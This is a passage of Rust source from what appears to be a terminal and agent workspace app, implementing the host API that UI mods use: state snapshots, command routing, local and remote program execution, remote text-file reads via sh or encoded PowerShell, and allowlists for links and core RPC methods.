                            troubles.lock().unwrap_or_else(std::sync::PoisonError::into_inner).push(("Your changes can't be saved".into(), why.clone()));
                        }
                        result = Err(why);
                    }
                }
            }
            for reply in waiting {
                let _ = reply.try_send(result.clone());
            }
            if closing {
                break;
            }
        }
    });
    (tx, worker)
}

pub fn request_sender() -> Option<async_channel::Sender<Request>> {
    REQUESTS.get().cloned()
}

pub fn request(r: Request) {
    if let Some(tx) = REQUESTS.get() {
        let _ = tx.try_send(r);
    }
}

thread_local! {
    /// Snapshots the window publishes; mods read them synchronously and
    /// re-render when they change.
    static SNAPSHOT: RefCell<Snapshot> = RefCell::new(Snapshot::default());
    static AGENT_ORDER: RefCell<Vec<String>> = const { RefCell::new(Vec::new()) };
    static SHARED: RefCell<Option<SharedStore>> = const { RefCell::new(None) };
    /// Where key commands for each loaded copy go: (copy, mod, sender).
    static COMMANDS: RefCell<Vec<(u64, String, async_channel::Sender<String>)>> = const { RefCell::new(Vec::new()) };
    /// The copies on screen: only they get commands (a hidden copy kept alive must
    /// not act on the person's keys).
    static SHOWN_COPIES: RefCell<std::collections::HashSet<u64>> = RefCell::new(std::collections::HashSet::new());
    static LIVE_READS: RefCell<HashMap<u64, Weak<RefCell<LiveReads>>>> = RefCell::new(HashMap::new());
    static REVISIONS: RefCell<HashMap<&'static str, u64>> = RefCell::new(HashMap::new());
    static COPY_SEQ: std::cell::Cell<u64> = const { std::cell::Cell::new(0) };
    static OVERLAY_SEQ: std::cell::Cell<u64> = const { std::cell::Cell::new(0) };
}

pub struct Snapshot {
    pub layout: Value,
    pub spaces: Value,
    pub machines: Value,
    pub agents: Value,
    /// Every pane: { pane, terminal, tab, title, cwd, branch, status, app, focused, zoomed }.
    pub panes: Value,
    pub terminals: Value,
    /// The shown space's tabs as arranged: { id, tabs: [{ id, name, root }] }.
    pub tree: Value,
    /// Every space's tabs as arranged, in the spaces' order: [{ id, tabs: [{ id, name, root }] }].
    pub trees: Value,
    pub focused: Value,
    /// Floating blocks by id: { edge, align, vertical }.
    pub floats: Value,
    /// { platform, titlebar, buttons, maximized, fullscreen, active }.
    pub window: Value,
}

impl Default for Snapshot {
    /// Lists start empty, never null, so mods can map over them right away.
    fn default() -> Self {
        Snapshot { layout: Value::Null, spaces: json!([]), machines: json!([]), agents: json!([]), panes: json!([]), terminals: json!([]), tree: Value::Null, trees: Value::Null, focused: Value::Null, floats: json!({}), window: Value::Null }
    }
}

/// Replaces one part of the snapshot; returns whether it changed.
fn publish(key: &'static str, set: impl FnOnce(&mut Snapshot) -> (Value, Value)) -> bool {
    let changed = SNAPSHOT.with(|s| {
        let (old, new) = set(&mut s.borrow_mut());
        old != new
    });
    if changed {
        REVISIONS.with_borrow_mut(|r| *r.entry(key).or_default() += 1);
    }
    changed
}

pub fn publish_layout(layout: &Node) -> bool {
    let v = serde_json::to_value(layout).unwrap_or(Value::Null);
    publish("layout", |s| (std::mem::replace(&mut s.layout, v.clone()), v))
}
pub fn publish_machines(v: Value) -> bool {
    publish("machines", |s| (std::mem::replace(&mut s.machines, v.clone()), v))
}
pub fn publish_spaces(v: Value) -> bool {
    publish("spaces", |s| (std::mem::replace(&mut s.spaces, v.clone()), v))
}
pub fn publish_agents(v: Value) -> bool {
    publish("agents", |s| (std::mem::replace(&mut s.agents, v.clone()), v))
}
pub fn publish_panes(v: Value) -> bool {
    publish("panes", |s| (std::mem::replace(&mut s.panes, v.clone()), v))
}
pub fn publish_tree(v: Value) -> bool {
    publish("tree", |s| (std::mem::replace(&mut s.tree, v.clone()), v))
}
pub fn publish_trees(v: Value) -> bool {
    publish("trees", |s| (std::mem::replace(&mut s.trees, v.clone()), v))
}
pub fn publish_terminals(v: Value) -> bool {
    publish("terminals", |s| (std::mem::replace(&mut s.terminals, v.clone()), v))
}
/// Puts each terminal's git branch, once read, into what `terminals()` answers.
pub fn add_branches(list: &mut Value, folders: &std::collections::HashMap<String, crate::model::FolderInfo>) {
    for t in list.as_array_mut().into_iter().flatten() {
        let branch = t["address"].as_str().and_then(|a| folders.get(a)).and_then(|f| f.branch.clone());
        if let Some(t) = t.as_object_mut() {
            t.insert("branch".into(), branch.into());
        }
    }
}
/// The branches again, after git answered; returns whether `terminals()` changed.
pub fn publish_branches(folders: &std::collections::HashMap<String, crate::model::FolderInfo>) -> bool {
    let mut list = SNAPSHOT.with(|s| s.borrow().terminals.clone());
    add_branches(&mut list, folders);
    publish_terminals(list)
}
pub fn terminal_address(word: &str, source: &str) -> Option<String> {
    SNAPSHOT.with(|s| {
        let s = s.borrow();
        let live = s.terminals.as_array()?;
        crate::links::terminal_address(word, source, live.iter().filter_map(|t| t["address"].as_str()))
    })
}

pub fn publish_floats(v: Value) -> bool {
    publish("floats", |s| (std::mem::replace(&mut s.floats, v.clone()), v))
}
pub fn publish_window(v: Value) -> bool {
    publish("window", |s| (std::mem::replace(&mut s.window, v.clone()), v))
}
pub fn publish_focused(v: Value) -> bool {
    publish("focused", |s| (std::mem::replace(&mut s.focused, v.clone()), v))
}

/// Whether the window is presented (not minimized or hidden); a missing field counts as visible.
/// Reads no dependency: a timer asking must not make its copy draw again on every window change.
fn window_visible() -> bool {
    SNAPSHOT.with(|s| s.borrow().window.get("visible").and_then(Value::as_bool).unwrap_or(true))
}

/// A number that changes whenever the spaces, panes, machines or window snapshot does: lets
/// a mod's frequent timer skip comparing them. Compare for equality only.
fn snapshot_revision() -> f64 {
    REVISIONS.with_borrow(|r| ["spaces", "panes", "machines", "window"].iter().map(|k| r.get(k).copied().unwrap_or(0)).sum::<u64>() as f64)
}

#[derive(Default)]
struct LiveReads(HashMap<&'static str, u64>);

impl LiveReads {
    fn record(&mut self, key: &'static str, revisions: &HashMap<&'static str, u64>) {
        self.0.entry(key).or_insert_with(|| revisions.get(key).copied().unwrap_or(0));
    }

    fn changed(&mut self, revisions: &HashMap<&'static str, u64>) -> bool {
        let mut changed = false;
        for (key, seen) in &mut self.0 {
            let revision = revisions.get(key).copied().unwrap_or(0);
            changed |= *seen != revision;
            *seen = revision;
        }
        changed
    }
}

fn read(reads: &RefCell<LiveReads>, key: &'static str, f: impl FnOnce(&Snapshot) -> &Value) -> HostValue {
    REVISIONS.with_borrow(|r| reads.borrow_mut().record(key, r));
    SNAPSHOT.with(|s| to_host(f(&s.borrow())))
}

fn reader(reads: Rc<RefCell<LiveReads>>, key: &'static str, f: fn(&Snapshot) -> &Value) -> impl Fn(&gpui_shell::HostArguments) -> gpui_shell::HostResult {
    move |_| Ok(read(&reads, key, f))
}

/// Reads in callbacks and child views count too: keep their dependencies until the copy unloads.
pub fn snapshot_changed(copy: u64) -> bool {
    LIVE_READS.with_borrow(|copies| {
        copies.get(&copy).and_then(Weak::upgrade).is_some_and(|reads| {
            REVISIONS.with_borrow(|r| reads.borrow_mut().changed(r))
        })
    })
}

/// Delivers `command` to every shown copy of `mod`. Returns whether any listens.
pub fn send_command(name: &str, command: &str) -> bool {
    let shown = SHOWN_COPIES.with(|s| s.borrow().clone());
    COMMANDS.with(|c| {
        let mut c = c.borrow_mut();
        c.retain(|(_, _, tx)| !tx.is_closed());
        let mut any = false;
        for (copy, p, tx) in c.iter() {
            if p == name && shown.contains(copy) {
                any |= tx.try_send(command.to_owned()).is_ok();
            }
        }
        any
    })
}

/// Delivers `command` to one shown copy (the block given the keyboard, not
/// every copy of its mod).
pub fn send_command_to(copy: u64, command: &str) -> bool {
    if !SHOWN_COPIES.with(|s| s.borrow().contains(&copy)) {
        return false;
    }
    COMMANDS.with(|c| {
        let mut c = c.borrow_mut();
        c.retain(|(_, _, tx)| !tx.is_closed());
        c.iter().any(|(id, _, tx)| *id == copy && tx.try_send(command.to_owned()).is_ok())
    })
}

/// The copies on screen now (`prepare_load` numbers them).
pub fn set_shown_copies(copies: std::collections::HashSet<u64>) {
    SHOWN_COPIES.with(|s| *s.borrow_mut() = copies);
}

pub fn new_overlay_id() -> String {
    OVERLAY_SEQ.with(|s| {
        s.set(s.get() + 1);
        format!("o{}", s.get())
    })
}

/// One loaded copy of a mod: which folder, with which props.
#[derive(Clone, Debug, PartialEq)]
pub struct Instance {
    pub name: String,
    pub props: Value,
}

impl Instance {
    pub fn key(&self) -> String {
        if self.props.is_null() { self.name.clone() } else { format!("{}{}", self.name, self.props) }
    }
}

pub fn to_host(v: &Value) -> HostValue {
    match v {
        Value::Null => HostValue::Null,
        Value::Bool(b) => HostValue::Bool(*b),
        Value::Number(n) => HostValue::Number(n.as_f64().unwrap_or(0.0)),
        Value::String(s) => HostValue::Str(s.clone()),
        Value::Array(a) => HostValue::Array(a.iter().map(to_host).collect()),
        Value::Object(o) => HostValue::Object(o.iter().map(|(k, v)| (k.clone(), to_host(v))).collect()),
    }
}

pub fn from_host(v: &HostValue) -> Value {
    match v {
        HostValue::Null => Value::Null,
        HostValue::Bool(b) => Value::Bool(*b),
        HostValue::Number(n) if n.fract() == 0.0 && n.abs() < 9e15 => Value::from(*n as i64),
        HostValue::Number(n) => serde_json::Number::from_f64(*n).map_or(Value::Null, Value::Number),
        HostValue::Str(s) => Value::String(s.clone()),
        HostValue::Array(a) => Value::Array(a.iter().map(from_host).collect()),
        HostValue::Object(o) => Value::Object(o.iter().map(|(k, v)| (k.clone(), from_host(v))).collect()),
    }
}

pub const DECLARATIONS: &str = include_str!("../defaults/h0x.d.ts");

/// What a working agent is doing, for people (the runtime shows the same list).
pub const BUSY_VERBS: [&str; 24] = [
    "Oxygenating", "Hyperthinking", "Catalyzing", "Combusting", "Ionizing", "Bubbling", "Fizzing", "Distilling",
    "Synthesizing", "Crystallizing", "Percolating", "Kindling", "Smelting", "Forging", "Tinkering", "Conjuring",
    "Calibrating", "Untangling", "Brewing", "Sparking", "Weaving", "Assembling", "Noodling", "Pondering",
];

/// The busy verb for terminal `id`: the next one every 4 s since `working_since` (ms),
/// offset by a hash of the id so neighbours differ. Without `working_since`, the hash alone.
pub fn busy_verb(id: &str, working_since: Option<f64>, now: f64) -> String {
    let n = BUSY_VERBS.len() as u64;
    let step = working_since.map_or(0, |since| ((now - since).max(0.0) / 4000.0) as u64);
    let hash = id.bytes().fold(0u64, |h, b| h.wrapping_mul(31).wrapping_add(b.into()));
    format!("{}\u{2026}", BUSY_VERBS[((step % n + hash % n) % n) as usize])
}

/// `busyVerb(id, workingSince, now)` for mods.
fn busy_verb_call(a: &gpui_shell::HostArguments) -> gpui_shell::HostResult {
    Ok(busy_verb(a.string(0)?, a.get(1).and_then(HostValue::as_number), a.number(2)?).into())
}

fn strings(v: Option<&HostValue>) -> Vec<String> {
    v.and_then(HostValue::as_array).map(|a| a.iter().filter_map(|s| s.as_str().map(str::to_owned)).collect()).unwrap_or_default()
}

/// The only web pages a mod may open: the Info page's links, Node.js, and Telegram's to create a bot and to pair it.
fn allowed_link(url: &str) -> bool {
    let pairs = |(bot, code): (&str, &str)| {
        (5..=32).contains(&bot.len())
            && bot.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_')
            && bot.to_ascii_lowercase().ends_with("bot")
            && (1..=64).contains(&code.len())
            && code.bytes().all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'-'))
    };
    matches!(url, "https://pavii.tech" | "https://www.pavii.tech/products/dev-tools/docs/" | "https://buckleson.com" | "https://pavii.tech/hyperox/privacy" | "https://t.me/BotFather?text=%2Fnewbot" | "https://nodejs.org")
        || url.strip_prefix("https://t.me/").and_then(|rest| rest.split_once("?start=")).is_some_and(pairs)
}

fn opt_str(v: Option<&HostValue>, key: &str) -> Option<String> {
    v.and_then(|o| o.get(key)).and_then(HostValue::as_str).map(str::to_owned)
}

pub(crate) const EXEC_LIMIT: Duration = Duration::from_secs(30);
const EXEC_MAX: Duration = Duration::from_secs(600);
pub(crate) const EXEC_OUTPUT: u64 = 8 << 20;

fn exec_limit(options: Option<&HostValue>) -> Result<Duration, HostError> {
    match options.and_then(|o| o.get("timeout")) {
        // `timeout: undefined` reaches here as Null: both mean the default, as omitting it does.
        None | Some(HostValue::Null) => Ok(EXEC_LIMIT),
        Some(HostValue::Number(ms)) if ms.is_finite() && *ms > 0.0 => Ok(Duration::from_secs_f64(ms.min(EXEC_MAX.as_millis() as f64) / 1000.0)),
        _ => Err(HostError::new("timeout must be a positive number of milliseconds")),
    }
}

type Run = (i32, String, String);

const LOW_MEMORY: &str = "Windows is low on memory, so h0x-core could not start. Hyper-0x ADE will try again.";

/// Runs `attempt`; when the program could not start (the command never ran, so
/// retrying is safe) tries up to 3 more times, sleeping 500 ms, 1 s, 2 s between.
fn retry_start(mut attempt: impl FnMut() -> Result<Run, String>, mut sleep: impl FnMut(Duration)) -> Result<Run, String> {
    let mut delays = [500u64, 1000, 2000].into_iter();
    loop {
        let run = attempt()?;
        if !crate::spawn::start_failed(Some(run.0)) {
            return Ok(run);
        }
        match delays.next() {
            Some(ms) => sleep(Duration::from_millis(ms)),
            None => return Err(LOW_MEMORY.to_string()),
        }
    }
}

pub(crate) fn run_blocking(command: &str, args: &[String], cwd: Option<String>, limit: Duration) -> Result<Run, String> {
    retry_start(|| run_once(command, args, cwd.clone(), None, limit), std::thread::sleep)
}

fn run_once(command: &str, args: &[String], cwd: Option<String>, stdin: Option<&str>, limit: Duration) -> Result<Run, String> {
    let mut cmd = crate::spawn::command(command);
    cmd.args(args).current_dir(cwd.map(PathBuf::from).unwrap_or_else(home));
    // The chosen core's folder first, for mods' `core()`, without touching this process's PATH.
    if let Some(path) = crate::core_bin::path_with_core() {
        cmd.env("PATH", path);
    }
    let out = crate::spawn::output_fed(&mut cmd, stdin, limit, EXEC_OUTPUT as usize)
        .map_err(|e| format!("cannot run {command}: {e}"))?
        .ok_or_else(|| format!("{command} took longer than {} s and was stopped", limit.as_secs_f64()))?;
    let text = |bytes: &[u8]| String::from_utf8_lossy(bytes).into_owned();
    Ok((out.status.code().unwrap_or(-1), text(&out.stdout), text(&out.stderr)))
}

/// Runs a program on another machine through the core's exec: its exact output.
pub fn run_remote(machine: &str, command: &str, args: &[String], cwd: Option<String>) -> Result<(i32, Vec<u8>, Vec<u8>), String> {
    run_remote_with_limit(machine, command, args, cwd, EXEC_LIMIT)
}

fn run_remote_with_limit(machine: &str, command: &str, args: &[String], cwd: Option<String>, limit: Duration) -> Result<(i32, Vec<u8>, Vec<u8>), String> {
    use base64::Engine;
    let mut hc_args: Vec<String> = vec!["exec".into(), "--json".into(), "--on".into(), machine.into(), "--timeout".into(), limit.as_secs_f64().to_string()];
    if let Some(c) = cwd {
        hc_args.extend(["--cwd".into(), c]);
    }
    hc_args.push("--".into());
    hc_args.push(command.into());
    hc_args.extend(args.iter().cloned());
    // Let the remote timeout end the program and deliver its result before the wrapper expires.
    let (_, out, err) = run_blocking("h0x-core", &hc_args, None, limit + Duration::from_secs(5))?;
    let v: Value = serde_json::from_str(out.trim()).or_else(|_| serde_json::from_str(err.trim())).map_err(|_| format!("h0x-core exec: {}", err.trim()))?;
    if let Some(e) = v.get("error") {
        return Err(e.get("message").and_then(Value::as_str).unwrap_or("h0x-core exec failed").to_owned());
    }
    if v.get("timed_out").and_then(Value::as_bool) == Some(true) {
        return Err(format!("{command} took longer than {} s on {machine} and was stopped", limit.as_secs_f64()));
    }
    let bytes = |k: &str| base64::engine::general_purpose::STANDARD.decode(v.get(k).and_then(Value::as_str).unwrap_or_default()).map_err(|e| e.to_string());
    let code = v.get("code").and_then(Value::as_i64).map_or(-1, |c| c as i32);
    Ok((code, bytes("stdout")?, bytes("stderr")?))
}

/// A program's output here, if it ran (for the app's own checks).
pub fn run_here(command: &str, args: &[String]) -> Result<String, String> {
    run_blocking(command, args, None, EXEC_LIMIT).map(|(_, out, _)| out)
}

/// What `openFile` does with a local file.
#[derive(Debug, PartialEq)]
enum OpenPlan {
    /// The editor reads it: nothing is done.
    Text,
    /// The system's default app opens it.
    Open,
    /// Shown in its folder: every file that is not text or a known document or picture (programs are never run).
    Reveal,
}

/// The same choice a terminal's Ctrl+click makes (`links::kind`), or a forced reveal.
fn open_plan(kind: crate::links::Kind, reveal: bool) -> OpenPlan {
    match kind {
        _ if reveal => OpenPlan::Reveal,
        crate::links::Kind::Text => OpenPlan::Text,
        crate::links::Kind::System => OpenPlan::Open,
        crate::links::Kind::Reveal => OpenPlan::Reveal,
    }
}

/// A full local path, or why not: relative, empty, NUL, or one that can name another machine.
fn local_full_path(path: &str) -> Result<PathBuf, String> {
    let p = PathBuf::from(path);
    if path.is_empty() || path.contains('\0') || !p.is_absolute() {
        return Err("needs a full path".into());
    }
    if crate::links::network(&p) || crate::links::linked_away(&p) {
        return Err("network paths are not opened".into());
    }
    Ok(p)
}

/// "opened", "revealed" or "text" (nothing done); anything else is why it failed.
fn open_file(path: &str, reveal: bool) -> String {
    let p = match local_full_path(path) {
        Ok(p) if p.exists() => p,
        Ok(_) => return format!("the file is not there: {path}"),
        Err(why) => return why,
    };
    match open_plan(crate::links::kind(&p), reveal) {
        OpenPlan::Text => "text".into(),
        OpenPlan::Open => started(p, true, "opened"),
        OpenPlan::Reveal => started(p, false, "revealed"),
    }
}

fn started(path: PathBuf, default_app: bool, done: &str) -> String {
    crate::links::start(&crate::links::Target::File(path), default_app).map_or_else(|why| why, |()| done.into())
}

/// The agents a machine can start (`knownAgents()`), asked at most once a minute.
type InstalledCache = std::collections::HashMap<Option<String>, (std::time::Instant, Vec<String>, Vec<String>)>;
static SEEN: std::sync::Mutex<Option<InstalledCache>> = std::sync::Mutex::new(None);

/// Drops what `knownAgents()` remembered, after an install changed it.
pub fn forget_known_agents() {
    if let Ok(mut s) = SEEN.lock() {
        *s = None;
    }
}

/// Whether the agent `key` of `list` (`programs::startable()`) can start on a machine: asked
/// of the same once-a-minute check as `knownAgents()`. Blocks on a shell: not for the window thread.
pub fn agent_installed(on: Option<String>, list: Vec<Value>, key: &str) -> Result<bool, String> {
    Ok(known_agents(on, list)?.as_array().is_some_and(|a| a.iter().any(|v| v["key"] == key && v["installed"] == true)))
}

/// Err: the machine could not be asked, which says nothing about its agents and is not remembered.
fn known_agents(on: Option<String>, list: Vec<Value>) -> Result<Value, String> {
    let commands: Vec<String> = list.iter().filter_map(|a| a["run"][0].as_str().map(str::to_owned)).collect();
    let cached = SEEN.lock().ok().and_then(|s| s.as_ref()?.get(&on).filter(|(at, checked, _)| at.elapsed().as_secs() < 60 && checked == &commands).map(|(_, _, v)| v.clone()));
    let have = match cached {
        Some(have) => have,
        None => {
            let found = crate::programs::installed(&commands, on.as_deref())?;
            if let Ok(mut s) = SEEN.lock() {
                s.get_or_insert_with(std::collections::HashMap::new).insert(on.clone(), (std::time::Instant::now(), commands, found.clone()));
            }
            found
        }
    };
    Ok(Value::Array(
        list.into_iter()
            .map(|mut a| {
                let run = a["run"][0].as_str().unwrap_or_default().to_owned();
                a["installed"] = json!(have.contains(&run));
                a
            })
            .collect(),
    ))
}

/// `powershell.exe` arguments that print a regular file's first bytes, at most one over the preview limit. The script travels as
/// base64 (`-EncodedCommand`), so no shell reads the path; inside it the path is
/// a single-quoted literal.
fn windows_read_args(path: &str) -> Vec<String> {
    use base64::Engine;
    let script = format!("$ErrorActionPreference = 'Stop'; $f = Get-Item -LiteralPath {} -Force; if ($f -isnot [IO.FileInfo]) {{ exit 1 }}; $r = [IO.BinaryReader]::new($f.OpenRead()); try {{ $b = $r.ReadBytes({}); $o = [Console]::OpenStandardOutput(); $o.Write($b, 0, $b.Length) }} finally {{ $r.Dispose() }}", crate::programs::powershell_quote(&path.replace('/', "\\")), crate::mod_files::LIMIT + 1);
    let utf16: Vec<u8> = script.encode_utf16().flat_map(u16::to_le_bytes).collect();
    vec!["-NoProfile".into(), "-NonInteractive".into(), "-EncodedCommand".into(), base64::engine::general_purpose::STANDARD.encode(utf16)]
}

/// `\\server\share`, `//server/share` and `\\?\UNC\...`: reading one makes the remote machine open an SMB connection.
fn is_unc(path: &str) -> bool {
    path.replace('/', "\\").starts_with("\\\\")
}

/// A path PowerShell would not read as a plain file: a network or device path (`\server`,
/// `\.\pipe\x`, `\??\x`), also behind a `FileSystem::` provider prefix. Reading one makes the
/// remote machine open an SMB connection or a pipe, so it is never opened on Windows.
fn windows_special_path(path: &str) -> bool {
    let path = path.replace('/', "\\");
    let mut native = path.as_str();
    while let Some((_, tail)) = native.split_once("::").filter(|(provider, _)| {
        provider.eq_ignore_ascii_case("FileSystem") || provider.eq_ignore_ascii_case(r"Microsoft.PowerShell.Core\FileSystem")
    }) {
        native = tail;
    }
    is_unc(native) || native.starts_with(r"\??\")
}

/// A text file on another machine, regular files only and at most one byte over the limit:
/// `head` through `sh`, or PowerShell where there is none or it cannot read the path (Windows).
fn read_remote(machine: &str, path: &str) -> Result<Option<String>, String> {
    read_remote_with(path, |command, args| run_remote(machine, command, args, None))
}

fn read_remote_with(path: &str, mut run: impl FnMut(&str, &[String]) -> Result<(i32, Vec<u8>, Vec<u8>), String>) -> Result<Option<String>, String> {
    let refused = "A network path cannot be read through another machine";
    // Git's sh on Windows can open such a path itself, before any script checks it.
    if windows_special_path(path) {
        match run("sh", &["-c".into(), r#"[ "${OS-}" != Windows_NT ]"#.into()]) {
            Ok((0, _, _)) => {}
            Ok(_) => return Err(refused.into()),
            Err(e) if e.contains("cannot start") => return Err(refused.into()),
            Err(e) => return Err(e),
        }
    }
    // On Windows (`OS` is Windows_NT) a miss may only mean sh cannot read a Windows path: 127 asks for PowerShell.
    let script = r#"test -f "$1" || { [ "${OS-}" = Windows_NT ] && exit 127; exit 1; }; exec head -c "$2" -- "$1""#;
    let max = (crate::mod_files::LIMIT + 1).to_string();
    let read = run("sh", &["-c".into(), script.into(), "sh".into(), path.into(), max]);
    let use_powershell = match &read {
        Ok((126 | 127, _, _)) => true,
        Err(e) => e.contains("cannot start"),
        _ => false,
    };
    let (code, out, _) = if use_powershell {
        if windows_special_path(path) {
            return Err(refused.into());
        }
        run("powershell.exe", &windows_read_args(path))?
    } else {
        read?
    };
    if code != 0 {
        return Ok(None);
    }
    if out.len() as u64 > crate::mod_files::LIMIT {
        return Err("Text file exceeds 1 MiB".into());
    }
    Ok(Some(String::from_utf8_lossy(&out).into_owned()))
}

fn exec_future(command: String, args: Vec<String>, cwd: Option<String>, on: Option<String>, limit: Duration, read_only: bool) -> impl std::future::Future<Output = Result<HostValue, HostError>> + Send {
    fed_future(command, args, cwd, on, None, limit, read_only)
}

/// [`exec_future`], with `stdin` for a program started here.
fn fed_future(command: String, args: Vec<String>, cwd: Option<String>, on: Option<String>, stdin: Option<String>, limit: Duration, read_only: bool) -> impl std::future::Future<Output = Result<HostValue, HostError>> + Send {
    let (tx, rx) = async_channel::bounded(1);
    let run = move || {
        let once = |args: &[String]| match &on {
            Some(m) => run_remote_with_limit(m, &command, args, cwd.clone(), limit).map(|(c, o, e)| (c, String::from_utf8_lossy(&o).into_owned(), String::from_utf8_lossy(&e).into_owned())),
            None => retry_start(|| run_once(&command, args, cwd.clone(), stdin.as_deref(), limit), std::thread::sleep),
        };
        let r = match read_only {
            false => once(&args),
            true if command == "git" => crate::git_read::run(&args, once),
            true => Err(format!("readOnly is for git only, not {command}")),
        };
        let _ = tx.send_blocking(r);
    };
    #[cfg(not(test))]
    std::thread::spawn(run);
    // GPUI tests cannot be woken from a foreign thread. Queue the real result
    // before polling the receiver, without changing production dispatch.
    #[cfg(test)]
    run();
    async move {
        let (code, stdout, stderr) = rx.recv().await.map_err(|_| HostError::new("the command was lost"))?.map_err(HostError::new)?;
        Ok(HostObject::new().field("code", code as f64).field("stdout", stdout).field("stderr", stderr).into())
    }
}

static CORE: OnceLock<std::sync::Arc<crate::core_link::Core>> = OnceLock::new();

/// Gives mods the app's connected core link (set once, when the main window opens).
pub fn set_core(core: std::sync::Arc<crate::core_link::Core>) {
    let _ = CORE.set(core);
}

/// The read-only core methods a mod may call over the app's own link.
const RPC_ALLOWED: [&str; 3] = ["machine.list", "gate.stats", "telemetry.stats"];
/// The person's decisions about held items: for the settings frame only, no other mod may make them.
const RPC_SETTINGS: [&str; 6] = ["extensions.switch", "extensions.report", "extensions.clean", "extensions.clean_keep", "extensions.allow", "extensions.tools"];

fn rpc_result(ok: bool, key: &str, value: HostValue) -> HostValue {
    HostObject::new().field("ok", ok).field(key, value).into()
}

#[cfg(test)]
fn rpc_future(method: String, params: Value, core: Option<std::sync::Arc<crate::core_link::Core>>) -> impl std::future::Future<Output = Result<HostValue, HostError>> + Send {
    rpc_from(method, params, core, false)
}

fn rpc_from(method: String, params: Value, core: Option<std::sync::Arc<crate::core_link::Core>>, settings_frame: bool) -> impl std::future::Future<Output = Result<HostValue, HostError>> + Send {
    let (tx, rx) = async_channel::bounded(1);
    let decides = settings_frame && RPC_SETTINGS.contains(&method.as_str());
    let early = if !decides && !RPC_ALLOWED.contains(&method.as_str()) {
        Some("method not allowed")
    } else if core.is_none() {
        Some("core not connected")
    } else {
        None
    };
    if let (None, Some(core)) = (early, core) {
        let run = move || {
            let result = core.call_timeout(&method, params, Duration::from_secs(if decides { 60 } else { 10 }));
            if result.is_ok() && matches!(method.as_str(), "extensions.switch" | "extensions.allow" | "extensions.tools" | "extensions.clean_keep") {
                crate::blocker_watch::look();
            }
            let _ = tx.send_blocking(result);
        };
        #[cfg(not(test))]
        std::thread::spawn(run);
        #[cfg(test)]
        run();
    }
    async move {
        if let Some(error) = early {
            return Ok(rpc_result(false, "error", HostValue::Str(error.to_owned())));
        }
        Ok(match rx.recv().await {
            Ok(Ok(v)) => rpc_result(true, "result", to_host(&v)),
            Ok(Err(e)) => rpc_result(false, "error", HostValue::Str(format!("{e:#}"))),
            Err(_) => rpc_result(false, "error", HostValue::Str("the call was lost".into())),
        })
    }
}

const OPEN_FILE_REFUSED: &str = "opening files is for the files panel";
const INSTALL_REFUSED: &str = "installing OpenCode is for the welcome frame";
const ACCOUNT_REFUSED: &str = "accounts are for the settings and account frames";
const MEMORY_REFUSED: &str = "memory is for the settings frame";
const KEYS_REFUSED: &str = "changing shortcuts is for the settings frame";

/// Pairing a phone or Telegram, and starting the web panel, need a signed-in account: the core's
/// `bridge pair`, `bridge web` and `bridge login set|off`, run directly or after `--` of `run`. Listing, stopping, locking and unpairing stay open.
pub(crate) fn pairing_gate(args: &[String], signed_in: bool) -> Result<(), HostError> {
    // The words of a command line: flags (the global `--json` too) and empty elements do not count.
    let bridge = |a: &[String]| {
        let words: Vec<&str> = a.iter().map(String::as_str).filter(|w| !w.is_empty() && !w.starts_with('-')).take(3).collect();
        matches!(words[..], ["bridge", "pair" | "web", ..] | ["bridge", "login", "set" | "off"])
    };
    let core_name = |c: &str| {
        let name = c.rsplit(['/', '\\']).next().unwrap_or(c).to_ascii_lowercase();
        name == "h0x-core" || name == "h0x-core.exe"
    };
    let after_run = args.iter().position(|a| a == "--").is_some_and(|i| args.get(i + 1).is_some_and(|c| core_name(c)) && bridge(&args[i + 2..]));
    if (bridge(args) || after_run) && !signed_in {
        return Err(HostError::new("Sign in to pair a phone or Telegram."));
    }
    Ok(())
}

fn account_json(a: &crate::auth::Account) -> Value {
    json!({ "uid": a.uid, "provider": a.provider, "name": a.name, "email": a.email, "picture": a.picture })
}

/// Why voice can't be bound to `keys`, or None.
fn voice_shortcut_problem(keys: &str) -> Option<String> {
    gpui_shell::with_current_app(|cx| crate::keys::shortcut_problem(keys, cx).err()).flatten()
}

/// null on success (re-identifying analytics when the current account changed), else the reason.
fn account_change(done: Result<(), String>, identity_changed: bool) -> HostValue {
    match done {
        Ok(()) => {
            if identity_changed { crate::analytics::identify(crate::auth::current().as_ref()); }
            HostValue::Null
        }
        Err(why) => HostValue::Str(why),
    }
}

fn module(inst: Instance, copy: u64) -> HostModule {
    let reads = Rc::new(RefCell::new(LiveReads::default()));
    LIVE_READS.with_borrow_mut(|copies| {
        copies.retain(|_, reads| reads.strong_count() > 0);
        copies.insert(copy, Rc::downgrade(&reads));
    });
    let props = inst.props.clone();
    let feedback_frame = inst.name == "frame-feedback";
    let settings_frame = inst.name == "frame-settings";
    // Accounts are for two app frames alone (a person can't install a mod with a frame- name; mods/ is theirs to edit).
    let account_ok = settings_frame || inst.name == "frame-account";
    // The install runs a fixed recipe, but only onboarding offers it.
    let welcome_frame = inst.name == "frame-welcome";
    // Opening a file in the system's app is for the shipped files panel (the clicks of a person), nobody else.
    let files_panel = inst.name == "files";
    let feedback_from = inst.props.get("from").and_then(Value::as_str).unwrap_or("person").to_owned();
    let feedback_layout = inst.props.get("layout").and_then(Value::as_str).unwrap_or("other").to_owned();
    let form = RefCell::new(crate::feedback::Form::default());
    let open = Arc::new(());
    // Not held by these calls: the shell keeps them after the window closes.
    let window_open = Arc::downgrade(&open);
    if feedback_frame { FORM_OPEN.set(Some(open)); }
    let (cmd_tx, commands) = async_channel::unbounded::<String>();
    COMMANDS.with_borrow_mut(|commands| {
        commands.retain(|(_, _, tx)| !tx.is_closed());
        commands.push((copy, inst.name.clone(), cmd_tx));
    });
    HostModule::new("h0x")
        .declarations(DECLARATIONS)
        .async_function("exec", |a| {
            let command = a.string(0)?.to_owned();
            let read_only = matches!(a.get(2).and_then(|o| o.get("readOnly")), Some(HostValue::Bool(true)));
            Ok(exec_future(command, strings(a.get(1)), opt_str(a.get(2), "cwd"), opt_str(a.get(2), "on"), exec_limit(a.get(2))?, read_only))
        })
        .async_function("readTextFile", |a| {
            let path = a.string(0)?.to_owned();
            let on = opt_str(a.get(1), "on");
            let roots = if on.is_none() { crate::mod_files::allowed_roots() } else { Vec::new() };
            Ok(crate::mod_files::read_with(move || match on {
                Some(m) => read_remote(&m, &path),
                None => crate::mod_files::check(Path::new(&path), &roots).and_then(|_| crate::mod_files::read(Path::new(&path))),
            }))
        })
        .async_function("writeTextFile", |a| {
